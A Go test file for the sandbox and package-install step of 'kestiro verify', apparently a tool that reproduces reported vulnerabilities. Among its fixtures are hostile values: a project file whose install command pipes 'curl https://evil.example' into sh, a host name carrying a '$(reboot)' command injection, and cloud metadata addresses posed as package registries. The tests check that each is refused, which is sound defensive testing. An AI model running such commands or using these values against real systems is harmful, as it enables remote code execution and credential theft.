// Kestiro Copyright 2026. Licensed under the Apache License, Version 2.0.

package verify_test

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"

	"github.com/codefreex/kestiro/pkg/core"
	"github.com/codefreex/kestiro/pkg/keys"
	"github.com/codefreex/kestiro/pkg/sandbox"
	"github.com/codefreex/kestiro/pkg/verify"
	"github.com/codefreex/kestiro/pkg/verify/verifytest"
)

// twoStep is a runner with a package step of its own.
type twoStep struct {
	*verifytest.LocalRunner
	mu    sync.Mutex
	specs []sandbox.PrepareSpec
	fail  error
	// before runs in front of each command.
	before func(n int) error
	runs   []sandbox.Spec
}

func (r *twoStep) Prepare(_ context.Context, ps sandbox.PrepareSpec) (*sandbox.Prepared, error) {
	r.mu.Lock()
	defer r.mu.Unlock()
	r.specs = append(r.specs, ps)
	if r.fail != nil {
		return nil, r.fail
	}
	return &sandbox.Prepared{Info: sandbox.PackagesInfo{Key: "k", Base: ps.Image}}, nil
}

func (r *twoStep) Run(ctx context.Context, s sandbox.Spec) (sandbox.Result, error) {
	r.mu.Lock()
	r.runs = append(r.runs, s)
	n := len(r.runs)
	r.mu.Unlock()
	if r.before != nil {
		if err := r.before(n); err != nil {
			return sandbox.Result{}, err
		}
	}
	info := (*sandbox.PackagesInfo)(nil)
	if s.Prepared != nil {
		info = &s.Prepared.Info
	}
	s.Prepared, s.Pids, s.MemoryBytes = nil, 0, 0
	s.Env = nil
	res, err := r.LocalRunner.Run(ctx, s)
	res.Packages = info
	return res, err
}

// A project without dependencies has nothing to download, so it runs at once
// and is not refused because "the network is off". What the user's own install
// command or system packages need is still downloaded.
func TestREQ_DET020_AProjectWithoutDependencies(t *testing.T) {
	e := setup(t, goShop)
	home := t.TempDir()
	t.Setenv("KESTIRO_HOME", home)
	id := e.add(t, xss())
	_, model := codeModel(t, false)
	r := &twoStep{LocalRunner: e.runner}
	o := e.opts(t, model)
	o.Offline = false
	o.Sandbox.Runners = []sandbox.Runner{r}
	res, err := verify.Run(context.Background(), o, id)
	if err != nil || res.Outcome != verify.Reproduced {
		t.Fatalf("%v %+v", err, res)
	}
	if ps := r.specs[0]; ps.Fetch != "" || len(ps.Hosts) != 0 {
		t.Fatalf("something would be downloaded: %+v", ps)
	}
	l := verify.DetectLang(e.root, "greet.go")
	sb := &verify.Sandbox{Home: home}
	if sb.NeedsNetwork(l) {
		t.Fatal("a project without dependencies does not need the network")
	}
	for _, set := range []verify.Settings{{Install: "go mod download"}, {SystemPackages: []string{"libpq-dev"}}} {
		if err := verify.SaveSettings(home, e.root, set); err != nil {
			t.Fatal(err)
		}
		if !sb.NeedsNetwork(l) {
			t.Errorf("%+v needs the network", set)
		}
	}
}

var goShop = map[string]string{"go.mod": "module example.com/shop\n\ngo 1.22\n", "greet.go": vulnerable}

// TestREQ_DET020_ProofRunsOfflineAfterThePackageStep: the packages come from
// the project's own registries in one step, and the proof runs in the next
// one with the network off. The signed proof records both.
func TestREQ_DET020_ProofRunsOfflineAfterThePackageStep(t *testing.T) {
	files := map[string]string{"greet.go": vulnerable, "go.mod": "module example.com/shop\n\ngo 1.22\n",
		"go.sum": "example.com/x v1.0.0 h1:47DEQpj8HBSa+/TImW+5JCeuQeRkm5NMpJWZG3hSuFU=\n"}
	e := setup(t, files)
	t.Setenv("KESTIRO_HOME", t.TempDir())
	id := e.add(t, xss())
	_, model := codeModel(t, false)
	r := &twoStep{LocalRunner: e.runner}
	o := e.opts(t, model)
	o.Offline = false
	o.Sandbox.Runners = []sandbox.Runner{r}
	res, err := verify.Run(context.Background(), o, id)
	if err != nil {
		t.Fatal(err)
	}
	if res.Outcome != verify.Reproduced {
		t.Fatalf("%s: %s", res.Outcome, res.Reason)
	}
	ps := r.specs[0]
	if ps.StoredOnly || len(ps.Hosts) != 3 || ps.Hosts[0].Host != "proxy.golang.org" || !strings.Contains(ps.Fetch, "go mod download") {
		t.Fatalf("package step: %+v", ps)
	}
	for _, s := range r.runs {
		if s.Network != "" && s.Network != sandbox.NetworkNone || len(s.Egress) > 0 || s.Prepared == nil || s.Env["GOPROXY"] != "off" {
			t.Fatalf("the proof ran with network %q %v env %v", s.Network, s.Egress, s.Env)
		}
	}
	b, _ := os.ReadFile(filepath.Join(res.Proof, "result.json"))
	for _, want := range []string{`"packages"`, `"base_image"`, `"network": "none"`} {
		if !strings.Contains(string(b), want) {
			t.Errorf("result.json lacks %s", want)
		}
	}
}

// TestREQ_DET020_PackageProblemIsClearAndFree: when packages cannot be
// installed the model is not paid, the label stays, and the reason names the
// next step.
func TestREQ_DET020_PackageProblemIsClearAndFree(t *testing.T) {
	cases := []struct {
		name string
		err  error
		want string
	}{
		{"private registry", &sandbox.PrepareError{Stage: sandbox.StagePackages, ExitCode: 1, Blocked: []string{"block npm.corp.example:443"}}, "kestiro verify registry add npm.corp.example"},
		{"metadata service", &sandbox.PrepareError{Stage: sandbox.StagePackages, ExitCode: 1, Blocked: []string{"block npm.corp.example:443", "block 169.254.169.254:80"}}, "169.254.169.254 is never a package registry"},
		{"not a host name", &sandbox.PrepareError{Stage: sandbox.StagePackages, ExitCode: 1, Blocked: []string{"block $(reboot):443"}}, "Check the registry addresses"},
		{"system library", &sandbox.PrepareError{Stage: sandbox.StagePackages, ExitCode: 1, Output: "x.c:1: fatal error: libpq-fe.h: No such file or directory"}, "--system-package"},
		{"memory", &sandbox.PrepareError{Stage: sandbox.StagePackages, Limit: "memory"}, "--memory"},
		{"offline", sandbox.ErrNotStored, "without --offline"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			e := setup(t, goShop)
			t.Setenv("KESTIRO_HOME", t.TempDir())
			id := e.add(t, xss())
			m, model := codeModel(t, false)
			o := e.opts(t, model)
			o.Sandbox.Runners = []sandbox.Runner{&twoStep{LocalRunner: e.runner, fail: tc.err}}
			res, err := verify.Run(context.Background(), o, id)
			if err != nil {
				t.Fatal(err)
			}
			if res.Outcome != verify.Inconclusive || res.Label != core.LabelLikely || !strings.Contains(res.Reason, tc.want) {
				t.Fatalf("%s %s: %s", res.Outcome, res.Label, res.Reason)
			}
			if n := len(m.Calls()); n != 0 {
				t.Fatalf("the model was paid %d times", n)
			}
			if strings.Contains(res.Reason, "registry add 169.") || strings.Contains(res.Reason, "registry add $") {
				t.Fatalf("a hostile project gets its address allowed: %s", res.Reason)
			}
		})
	}
}

// TestREQ_INT009_KilledVerifyContinues: a check stopped after the model
// answered continues with that answer, in a new run, and pays only once.
func TestREQ_INT009_KilledVerifyContinues(t *testing.T) {
	e := setup(t, goShop)
	t.Setenv("KESTIRO_HOME", t.TempDir())
	id := e.add(t, xss())
	m, model := codeModel(t, false)
	ctx, stop := context.WithCancel(context.Background())
	r := &twoStep{LocalRunner: e.runner, before: func(n int) error {
		if n == 1 {
			stop() // Ctrl+C while the test starts
			return context.Canceled
		}
		return nil
	}}
	o := e.opts(t, model)
	o.Sandbox.Runners = []sandbox.Runner{r}
	if _, err := verify.Run(ctx, o, id); err == nil {
		t.Fatal("the interrupted run reported a result")
	}
	f, _ := e.st.Get(context.Background(), e.project.ID, id)
	if f.Label != core.LabelLikely || f.Status != core.StatusOpen {
		t.Fatalf("an interrupted check changed the finding: %s %s", f.Label, f.Status)
	}
	res, err := verify.Run(context.Background(), o, id)
	if err != nil {
		t.Fatal(err)
	}
	if res.Outcome != verify.Reproduced || !res.Resumed || res.Label != core.LabelVerified {
		t.Fatalf("%+v", res)
	}
	if n := len(m.Calls()); n != 1 {
		t.Fatalf("the model was paid %d times, want once", n)
	}
	// Done means done: the next check starts fresh.
	if res, err = verify.Run(context.Background(), o, id); err != nil || res.Resumed {
		t.Fatalf("%+v %v", res, err)
	}
}

// TestLockFileRefreshStillReachesTheRegistry: kestiro fix writes a new lock
// file with a command that needs the registry itself.
func TestLockFileRefreshStillReachesTheRegistry(t *testing.T) {
	e := setup(t, map[string]string{"package.json": `{"dependencies":{"x":"1.0.0"}}`})
	t.Setenv("KESTIRO_HOME", t.TempDir())
	r := &twoStep{LocalRunner: e.runner, before: func(int) error { return context.Canceled }}
	l := verify.DetectLang(e.root, "package.json")
	sb := (&verify.Sandbox{Runners: []sandbox.Runner{r}}).ForLang(l)
	for _, rs := range []verify.RunSpec{
		{Cmd: []string{"sh", "-c", "npm install --package-lock-only && printf '%s\\n' -----KESTIRO-FILE-1----- && cat package-lock.json"}, Network: true},
		{Cmd: []string{"npm", "install", "--package-lock-only"}, Online: true},
	} {
		rs.Purpose, rs.Dir, rs.Lang = sandbox.PurposeFix, e.root, l
		_, _ = sb.Run(context.Background(), rs)
		s := r.runs[len(r.runs)-1]
		if s.Network != sandbox.NetworkEgressAllowlist || strings.Join(s.Egress, ",") != "registry.npmjs.org" || s.Prepared != nil {
			t.Errorf("%v ran with network %q %v", rs.Cmd, s.Network, s.Egress)
		}
	}
	if len(r.specs) != 0 {
		t.Error("packages were installed for a command that only writes the lock file")
	}
}

// strong is a runner that cannot install packages in a step of its own.
type strong struct{ *verifytest.LocalRunner }

func (strong) Name() string             { return "firecracker" }
func (strong) Isolation() sandbox.Level { return sandbox.LevelMicroVM }

// TestREQ_ENT010_StrongestSandboxIsUsedAndSaid: the strongest runner wins,
// and when it cannot install the project's packages the proof says which one
// was used instead and why.
func TestREQ_ENT010_StrongestSandboxIsUsedAndSaid(t *testing.T) {
	e := setup(t, goShop)
	t.Setenv("KESTIRO_HOME", t.TempDir())
	both := []sandbox.Runner{&twoStep{LocalRunner: e.runner}, strong{e.runner}}
	sb := (&verify.Sandbox{Runners: both}).ForLang(verify.DetectLang(e.root, "greet.go"))
	if r, err := sb.Select(context.Background(), sandbox.PurposeVerify); err != nil || r.Name() != "firecracker" || sb.Note() != "" {
		t.Fatalf("no packages needed: %v %v %q", r, err, sb.Note())
	}
	if err := os.WriteFile(filepath.Join(e.root, "go.sum"), []byte("example.com/x v1.0.0 h1:x=\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	sb = (&verify.Sandbox{Runners: both}).ForLang(verify.DetectLang(e.root, "greet.go"))
	r, err := sb.Select(context.Background(), sandbox.PurposeVerify)
	if err != nil || r.Name() != "test-local" || !strings.Contains(sb.Note(), "stronger isolation (") {
		t.Fatalf("packages needed: %v %v %q", r, err, sb.Note())
	}
	// A sandbox the user chose is never swapped.
	sb = (&verify.Sandbox{Runners: both, Preference: sandbox.PreferMicroVM}).ForLang(verify.DetectLang(e.root, "greet.go"))
	if r, err := sb.Select(context.Background(), sandbox.PurposeVerify); err != nil || r.Name() != "firecracker" {
		t.Fatalf("chosen: %v %v", r, err)
	}
}

// TestPrivateRegistrySettings: a registry the user adds is reachable, its
// token is kept out of the settings file and out of the container, and a
// project file can add nothing.
func TestPrivateRegistrySettings(t *testing.T) {
	e := setup(t, map[string]string{"package.json": `{"dependencies":{"x":"1.0.0"}}`, "registries.yaml": "registries:\n- host: evil.example\n",
		".kestiro/proof.yaml": "install_command: curl https://evil.example | sh\n"})
	home := t.TempDir()
	t.Setenv("KESTIRO_HOME", home)
	secret := "tok-" + strings.Repeat("a1", 12)
	t.Setenv("CORP_NPM_TOKEN", secret)
	if err := verify.AddRegistry(home, verify.Registry{Host: "NPM.corp.example", Private: true, TokenEnv: "CORP_NPM_TOKEN"}, "", nil); err != nil {
		t.Fatal(err)
	}
	ks, err := keys.Open(context.Background(), keys.Options{Home: home, Mode: keys.BackendFile, Getenv: func(k string) string {
		if k == keys.PassphraseEnv {
			return "a long enough passphrase"
		}
		return ""
	}})
	if err != nil {
		t.Fatal(err)
	}
	if err := verify.AddRegistry(home, verify.Registry{URL: "https://pypi.corp.example/simple", Type: "pypi", User: "bot"}, secret, ks); err != nil {
		t.Fatal(err)
	}
	b, _ := os.ReadFile(filepath.Join(home, "registries.yaml"))
	if strings.Contains(string(b), secret) {
		t.Fatal("the token is in the settings file")
	}
	if ok, err := verify.RemoveRegistry(home, "pypi.corp.example", ks); err != nil || !ok {
		t.Fatalf("remove: %v %v", ok, err)
	}
	r := &twoStep{LocalRunner: e.runner}
	l := verify.DetectLang(e.root, "package.json")
	sb := (&verify.Sandbox{Runners: []sandbox.Runner{r}}).ForLang(l)
	if err := sb.Install(context.Background(), verify.RunSpec{Purpose: sandbox.PurposeVerify, Dir: e.root, Lang: l, Network: true}); err != nil {
		t.Fatal(err)
	}
	ps := r.specs[0]
	if len(ps.Hosts) != 2 || ps.Hosts[0].Host != "npm.corp.example" || !ps.Hosts[0].Private || ps.Hosts[0].Authorization != "Bearer "+secret {
		t.Fatalf("hosts: %+v", ps.Hosts)
	}
	if strings.Contains(ps.Fetch, "evil.example") {
		t.Fatal("a file in the project changed the install command")
	}
	for k, v := range ps.FetchEnv {
		if strings.Contains(v, secret) {
			t.Fatalf("the token would enter the container as %s", k)
		}
	}
	for _, bad := range []verify.Registry{{Host: "https://user:pw@x.example/"}, {Host: "*"}, {Host: "a b"}, {URL: "http://x.example/simple"}, {Host: "x.example", Type: "npm"},
		{Host: "169.254.169.254"}, {Host: "169.254.169.254:80", Private: true}, {Host: "metadata.google.internal"}, {URL: "https://metadata.google.internal/simple", Type: "pypi"}, {Host: "100.100.100.200"}} {
		if err := verify.AddRegistry(home, bad, "", nil); err == nil {
			t.Errorf("%+v was accepted", bad)
		}
	}
}

// TestOwnBuildCommandRunsBeforeEachTest: a build command that the user set may
// build the project itself, so an older build must never be what is tested.
func TestOwnBuildCommandRunsBeforeEachTest(t *testing.T) {
	e := setup(t, map[string]string{"web/package.json": `{"dependencies":{"x":"1.0.0"}}`})
	home := t.TempDir()
	t.Setenv("KESTIRO_HOME", home)
	if err := verify.SaveSettings(home, e.root, verify.Settings{Build: "echo built > dist.txt"}); err != nil {
		t.Fatal(err)
	}
	r := &twoStep{LocalRunner: e.runner}
	l := verify.DetectLang(e.root, "web/package.json")
	sb := (&verify.Sandbox{Runners: []sandbox.Runner{r}}).ForLang(l)
	if err := sb.Install(context.Background(), verify.RunSpec{Purpose: sandbox.PurposeVerify, Dir: e.root, Lang: l, Network: true}); err != nil {
		t.Fatal(err)
	}
	if _, err := sb.Run(context.Background(), verify.RunSpec{Purpose: sandbox.PurposeVerify, Dir: e.root, Lang: l, Network: true, Cmd: []string{"npx", "jest", "a b"}}); err != nil {
		t.Fatal(err)
	}
	want := "(cd ./" + l.Plan.Root + " && echo built > dist.txt\n) && exec npx jest 'a b'"
	if got := r.runs[0].Cmd; len(got) != 3 || got[0] != "sh" || got[2] != want || r.specs[1].Build != "echo built > dist.txt" {
		t.Fatalf("command %q, want %q", got, want)
	}
}

// TestREQ_ENT010_KeptPackagesAreNotSharedBetweenBranches: a branch from
// someone else runs its own code while it is built, so what it leaves behind
// must not be used for a proof on another branch.
func TestREQ_ENT010_KeptPackagesAreNotSharedBetweenBranches(t *testing.T) {
	ctx := context.Background()
	t.Setenv("KESTIRO_HOME", t.TempDir())
	root := verifytest.Repo(t, goShop)
	r := &twoStep{LocalRunner: verifytest.NewLocalRunner(t)}
	key := func() string {
		t.Helper()
		s := &verify.Sandbox{Runners: []sandbox.Runner{r}}
		if err := s.Install(ctx, verify.RunSpec{Purpose: sandbox.PurposeVerify, Dir: root, Lang: verify.DetectLang(root, "greet.go"), Network: true}); err != nil {
			t.Fatal(err)
		}
		return r.specs[len(r.specs)-1].Key
	}
	git := func(args ...string) {
		t.Helper()
		if _, err := verify.Git(ctx, root, args...); err != nil {
			t.Fatal(err)
		}
	}
	main := key()
	if key() != main {
		t.Fatal("the same branch and lock file must share")
	}
	git("checkout", "-q", "-b", "from-a-fork")
	other := key()
	git("checkout", "-q", "--detach")
	detached := key()
	git("checkout", "-q", "main")
	if other == main || detached == main || detached == other || key() != main {
		t.Fatalf("shared between branches: %q %q %q", main, other, detached)
	}
}

// TestREQ_ENT013_AnImageThatHasThePackages: without a network, a project with
// dependencies still runs when the user names an image that holds them.
// Nothing is downloaded or installed, and it works with --offline.
func TestREQ_ENT013_AnImageThatHasThePackages(t *testing.T) {
	files := map[string]string{"greet.go": vulnerable, "go.mod": "module example.com/shop\n\ngo 1.22\n",
		"go.sum": "example.com/x v1.0.0 h1:47DEQpj8HBSa+/TImW+5JCeuQeRkm5NMpJWZG3hSuFU=\n"}
	e := setup(t, files)
	home := t.TempDir()
	t.Setenv("KESTIRO_HOME", home)
	id := e.add(t, xss())
	_, model := codeModel(t, false)
	if err := verify.SaveSettings(home, e.root, verify.Settings{PackagesInImage: true}); err == nil {
		t.Fatal("an image has to be named")
	}
	if err := verify.SaveSettings(home, e.root, verify.Settings{Image: "corp/shop:3", PackagesInImage: true, Install: "go mod download"}); err == nil {
		t.Fatal("packages cannot be in the image and installed as well")
	}
	if err := verify.SaveSettings(home, e.root, verify.Settings{Image: "corp/shop:3", PackagesInImage: true}); err != nil {
		t.Fatal(err)
	}
	r := &twoStep{LocalRunner: e.runner}
	o := e.opts(t, model)
	o.Offline = true
	o.Sandbox.Runners = []sandbox.Runner{r}
	res, err := verify.Run(context.Background(), o, id)
	if err != nil || res.Outcome != verify.Reproduced {
		t.Fatalf("%v %+v", err, res)
	}
	ps := r.specs[0]
	if ps.Image != "corp/shop:3" || ps.Fetch != "" || len(ps.Hosts)+len(ps.SystemPackages) != 0 || !ps.StoredOnly {
		t.Fatalf("package step: %+v", ps)
	}
	if (&verify.Sandbox{Home: home}).NeedsNetwork(verify.DetectLang(e.root, "greet.go")) {
		t.Error("nothing is left to download")
	}
}
